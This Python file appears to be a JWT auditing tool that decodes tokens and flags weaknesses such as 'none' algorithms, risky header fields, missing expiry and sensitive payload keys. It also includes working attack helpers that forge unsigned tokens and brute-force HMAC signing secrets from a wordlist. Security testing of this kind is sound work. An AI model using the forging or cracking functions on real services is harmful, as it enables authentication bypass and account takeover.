import base64
import hashlib
import hmac
import json
import time
from typing import Any

SENSITIVE_KEYS = {"password", "passwd", "pwd", "secret", "ssn", "api_key", "apikey", "private_key", "token"}
RISKY_HEADERS = {"jku", "jwk", "x5u", "x5c", "kid"}
HMAC_ALGS = {
    "HS256": hashlib.sha256,
    "HS384": hashlib.sha384,
    "HS512": hashlib.sha512,
}


def b64url_decode(data: str) -> bytes:
    padding = "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data + padding)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def decode_jwt(token: str) -> dict[str, Any]:
    token = token.strip()
    if token.lower().startswith("bearer "):
        token = token[7:].strip()

    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError(f"Invalid JWT format: expected 3 dot-separated parts, got {len(parts)}")

    try:
        header = json.loads(b64url_decode(parts[0]).decode("utf-8"))
        payload = json.loads(b64url_decode(parts[1]).decode("utf-8"))
    except Exception as exc:
        raise ValueError(f"Failed to decode JWT JSON: {exc}") from exc

    return {
        "raw": token,
        "parts": parts,
        "header": header,
        "payload": payload,
        "signature": parts[2],
    }


def analyze_token(decoded: dict[str, Any]) -> list[dict[str, str]]:
    findings: list[dict[str, str]] = []
    header = decoded["header"]
    payload = decoded["payload"]
    alg = str(header.get("alg", ""))
    now = int(time.time())

    # Algorithm checks
    if not alg:
        findings.append({"severity": "HIGH", "check": "alg", "detail": "Missing 'alg' header."})
    elif alg.lower() == "none":
        findings.append({"severity": "CRITICAL", "check": "alg:none", "detail": f"Insecure algorithm '{alg}' allows unsigned tokens."})
    elif alg in HMAC_ALGS:
        findings.append({"severity": "INFO", "check": "alg", "detail": f"Symmetric HMAC algorithm ({alg}) — test for weak secrets."})

    # Risky header parameters
    for key in header:
        if key.lower() in RISKY_HEADERS:
            findings.append({
                "severity": "MEDIUM",
                "check": f"header:{key}",
                "detail": f"Header contains '{key}' — verify server does not blindly trust or inject it (SSRF/SQLi/path traversal).",
            })

    # Claim hygiene
    exp = payload.get("exp")
    if exp is None:
        findings.append({"severity": "MEDIUM", "check": "claim:exp", "detail": "Missing 'exp' claim — token may never expire."})
    elif isinstance(exp, (int, float)):
        if exp < now:
            findings.append({"severity": "LOW", "check": "claim:exp", "detail": "Token is already expired."})
        elif exp - now > 86400 * 30:
            findings.append({"severity": "LOW", "check": "claim:exp", "detail": "Token lifetime exceeds 30 days."})

    if "iat" not in payload:
        findings.append({"severity": "INFO", "check": "claim:iat", "detail": "Missing 'iat' (issued-at) claim."})

    # Sensitive data in payload (JWT payload is only Base64URL-encoded, not encrypted)
    for key in payload:
        if key.lower() in SENSITIVE_KEYS:
            findings.append({
                "severity": "HIGH",
                "check": f"payload:{key}",
                "detail": f"Potentially sensitive key '{key}' exposed in unencrypted JWT payload.",
            })

    return findings


def forge_none_token(decoded: dict[str, Any], alg_variant: str = "none") -> str:
    header = dict(decoded["header"])
    header["alg"] = alg_variant
    h_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p_b64 = decoded["parts"][1]
    return f"{h_b64}.{p_b64}."


def crack_hmac_secret(decoded: dict[str, Any], wordlist_path: str) -> str | None:
    alg = decoded["header"].get("alg", "")
    hash_fn = HMAC_ALGS.get(alg)
    if not hash_fn:
        raise ValueError(f"Algorithm '{alg}' is not a supported HMAC algorithm (HS256/HS384/HS512).")

    signing_input = f"{decoded['parts'][0]}.{decoded['parts'][1]}".encode("ascii")
    target_sig = decoded["signature"]

    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            secret = line.rstrip("\r\n")
            digest = hmac.new(secret.encode("utf-8"), signing_input, hash_fn).digest()
            if hmac.compare_digest(b64url_encode(digest), target_sig):
                return secret
    return None
